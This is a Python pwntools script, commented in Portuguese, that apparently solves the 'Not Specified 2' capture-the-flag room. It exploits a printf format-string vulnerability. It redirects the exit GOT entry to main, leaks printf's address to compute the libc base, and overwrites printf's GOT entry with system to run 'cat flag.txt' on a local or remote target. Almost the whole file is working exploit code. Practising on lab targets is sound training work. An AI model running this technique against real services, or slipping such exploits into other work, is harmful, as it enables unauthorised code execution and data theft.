#!/usr/bin/env python3
"""Explora a format string de Not Specified 2 e lê flag.txt."""

import argparse
import re
from pathlib import Path

from pwn import ELF, context, fmtstr_payload, p64, process, remote, u64


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("target", help="IP remoto ou caminho do binário com --local")
    parser.add_argument("--local", action="store_true")
    parser.add_argument("--port", type=int, default=5000)
    parser.add_argument("--binary", type=Path, help="notspecified2 do pacote da sala")
    parser.add_argument("--libc", type=Path, help="libc.so.6 do mesmo diretório")
    args = parser.parse_args()

    binary = (args.binary or (Path(args.target) if args.local else None))
    if binary is None:
        parser.error("informe --binary ao acessar o serviço remoto")
    binary = binary.resolve()
    libc_path = (args.libc or binary.parent / "libc.so.6").resolve()
    elf = ELF(str(binary), checksec=False)
    libc = ELF(str(libc_path), checksec=False)
    context.binary = elf
    context.log_level = "error"
    tube = (
        process(str(binary), cwd=str(binary.parent))
        if args.local else remote(args.target, args.port)
    )
    tube.recvuntil(b"username:")

    # A entrada começa no argumento 6 do printf. Redirecionar exit a main
    # permite as etapas de escrita e leitura na mesma conexão.
    loop = fmtstr_payload(6, {elf.got["exit"]: elf.sym["main"]}, write_size="short")
    tube.send(loop)
    tube.recvuntil(b"username:")

    # Após 16 bytes de formato, o ponteiro anexado ocupa o argumento 8.
    leak_request = b"LEAK:%8$s:END".ljust(16, b"A") + p64(elf.got["printf"])
    tube.send(leak_request)
    response = tube.recvuntil(b"username:")
    leaked = response.split(b"LEAK:", 1)[1].split(b":END", 1)[0]
    printf_address = u64(leaked.ljust(8, b"\x00"))
    libc.address = printf_address - libc.sym["printf"]
    print(f"printf: {printf_address:#x}; libc: {libc.address:#x}")

    write_system = fmtstr_payload(
        6, {elf.got["printf"]: libc.sym["system"]}, write_size="byte"
    )
    if len(write_system) > 512:
        raise ValueError("payload de formato excede o read de 512 bytes")
    tube.send(write_system)
    tube.recvuntil(b"username:")
    tube.send(b"cat flag.txt\x00")
    result = tube.recvuntil(b"username:", timeout=5)
    match = re.search(rb"THM\{[^}]+\}", result)
    print(match.group().decode() if match else result.decode(errors="replace"))
    tube.close()


if __name__ == "__main__":
    main()
